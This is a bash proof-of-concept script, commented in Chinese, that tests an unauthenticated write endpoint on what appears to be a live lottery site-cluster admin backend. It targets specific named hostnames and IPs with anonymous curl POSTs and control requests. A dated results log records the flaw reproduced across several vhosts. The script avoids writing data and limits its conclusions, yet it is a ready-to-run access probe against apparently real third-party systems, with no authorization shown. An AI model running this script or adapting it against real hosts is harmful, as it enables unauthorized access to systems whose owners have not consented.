#!/usr/bin/env bash
# ============================================================
# IIS10 / ASP.NET 彩票站群管理后台
# /AutoBuhuoSetting/SaveBuhuo —— 漏挂 [Authorize] 的写 Action 未授权访问验证
# 前置：目标可达；裸 TLS 必须带正确 SNI（--resolve 钉 vhost）；无需任何 Cookie/账号
# ============================================================
TARGET_HOST="${TARGET_HOST:-11744330-lys8.mm5555.co}"
TARGET_IP="${TARGET_IP:-177.4.34.52}"     # IP 会漂移（206.119.87.20 / 177.4.34.52），现查 DNS/DoH
UA="Mozilla/5.0"

req () { # req <path> <method>
  local path="$1" method="${2:-GET}"
  if [ "$method" = "GET" ]; then
    curl -sk --noproxy '*' --http1.1 --max-time 20 \
      --resolve "${TARGET_HOST}:443:${TARGET_IP}" \
      -H "Host: ${TARGET_HOST}" -A "$UA" \
      -D /tmp/h.txt -o /tmp/b.bin -w '%{http_code} %{size_download}\n' \
      "https://${TARGET_HOST}${path}"
  else
    printf '' > /tmp/empty.bin
    curl -sk --noproxy '*' --http1.1 --max-time 20 \
      --resolve "${TARGET_HOST}:443:${TARGET_IP}" \
      -H "Host: ${TARGET_HOST}" -A "$UA" -X "$method" \
      -H 'Content-Type: application/x-www-form-urlencoded; charset=utf-8' \
      --data-binary @/tmp/empty.bin \
      -D /tmp/h.txt -o /tmp/b.bin -w '%{http_code} %{size_download}\n' \
      "https://${TARGET_HOST}${path}"
  fi
  echo "--- ${method} ${path}"
  grep -iE '^(HTTP/|Location:|Content-Type:|Allow:|Set-Cookie:)' /tmp/h.txt | tr -d '\r'
  echo "    body: $(cat /tmp/b.bin)"
}

echo "### 1. 该 Action 存在且只收 POST"
req /AutoBuhuoSetting/SaveBuhuo GET          # 期望 405 + Allow: POST

echo
echo "### 2. 匿名空体 POST —— 核心判定"
req /AutoBuhuoSetting/SaveBuhuo POST
# 期望：200 / Content-Type: application/json; charset=utf-8 / 42B
#       {"State":1,"Msg":"代理不允许补货!"} / 无 Location / 无 Set-Cookie
# ⇒ 请求穿过鉴权层进入写 Action 业务代码，未授权访问写面成立

echo
echo "### 3. 对照：同站其它写面受 [Authorize] 保护（排除整站鉴权失效）"
for p in /Agent/SaveAgent /Agent/SaveSubAgent /Agent/editAccount /Agent/extractAccount \
         /Agent/UnlockMember /Member/Online; do
  req "$p" POST
  # 期望：302 + Location: https://<host>/Member/Index?ReturnUrl=%2F<控制器>%2F<Action>
done

echo
echo "### 4. 同控制器同族 / 负控"
req /AutoBuhuoSetting/Index GET              # 302 → /Member/Index?ReturnUrl=%2FHome%2FError
req /AutoBuhuoSetting/MaxBuhuo GET           # 同上
req /AutoBuhuoSetting/NoSuchActionZz9 GET    # 404 len0（负控，排除路由不存在假阴性）

echo
echo "### 5. 参数绑定判别（可选，保持无副作用：只用非法/全零 GUID）"
for body in 'orgId=00000000-0000-0000-0000-000000000000' 'agentId=00000000-0000-0000-0000-000000000000'; do
  printf '%s' "$body" > /tmp/b.bin
  curl -sk --noproxy '*' --http1.1 --max-time 20 \
    --resolve "${TARGET_HOST}:443:${TARGET_IP}" -H "Host: ${TARGET_HOST}" -X POST \
    -H 'Content-Type: application/x-www-form-urlencoded; charset=utf-8' \
    --data-binary @/tmp/b.bin -o /tmp/r.bin -w "${body} -> %{http_code} %{size_download}\n" \
    "https://${TARGET_HOST}/AutoBuhuoSetting/SaveBuhuo"
  cat /tmp/r.bin; echo
done
# 实测：正文不变，仍为「代理不允许补货!」→ 拒绝依据是匿名调用者被识别成的代理身份权限位，不是参数

# ------------------------------------------------------------
# 实测台账（2026-11-06，task#19 / finding 1036，零 Cookie，并发 1）
#  vhost 11744330-lys8.mm5555.co @177.4.34.52
#    GET  /AutoBuhuoSetting/SaveBuhuo   -> 405 Allow: POST, len 0
#    POST 空体                          -> 200, 42B, application/json
#                                          {"State":1,"Msg":"代理不允许补货!"}
#                                          无 Location / 无 Set-Cookie
#    POST /Agent/SaveAgent 空体         -> 302 .../Member/Index?ReturnUrl=%2FAgent%2FSaveAgent
#    POST /Agent/SaveSubAgent           -> 302 ...%2FAgent%2FSaveSubAgent
#    POST /Agent/editAccount            -> 302 ...%2FAgent%2FeditAccount
#    POST /Agent/extractAccount         -> 302 ...%2FAgent%2FextractAccount
#    POST /Agent/UnlockMember           -> 302 ...%2FAgent%2FUnlockMember
#    POST /Member/Online                -> 302 ...%2FMember%2FOnline
#    GET  /AutoBuhuoSetting/Index       -> 302 .../Member/Index?ReturnUrl=%2FHome%2FError
#    GET  /AutoBuhuoSetting/MaxBuhuo    -> 302 ...ReturnUrl=%2FHome%2FError
#    GET  /AutoBuhuoSetting/Index1|SetBuhuo|UpdateBuhuo|SaveSetting|GetBuhuo|BuhuoList|
#         List|BuhuoSetting|SaveAutoBuhuo|SaveBuhuoStatus|EditBuhuo|DelBuhuo|Save -> 404 len0
#
#  横向复现（同一请求，POST 空体 / GET 各一发）：
#    177.4.34.52  : 27832858-lys8.mm5555.co / 11247859-ktv55.mm5555.co / 83611409-cey6.mm5555.co
#    206.119.87.20: 69820165-lys8.mm5555.co / 22562994-lys8.mm5555.co
#    -> 5/5 全部 POST 200|42B|同一正文，GET 405|Allow: POST
#
#  影响边界（必须照抄，别升级结论）：
#    该 200 正文是业务层拒绝（代理不允许补货），不是成功写入。
#    加 orgId/agentId/id（全零 GUID、非法串）后正文不变 → 判定依据是匿名者被赋予的
#    代理身份权限位（站级硬编码 _agId / _level="11"），与参数无关。
#    ⇒ 结论止于“未鉴权即可调用该写 Action”，不得表述为“已改补货状态/已写数据”。
# ------------------------------------------------------------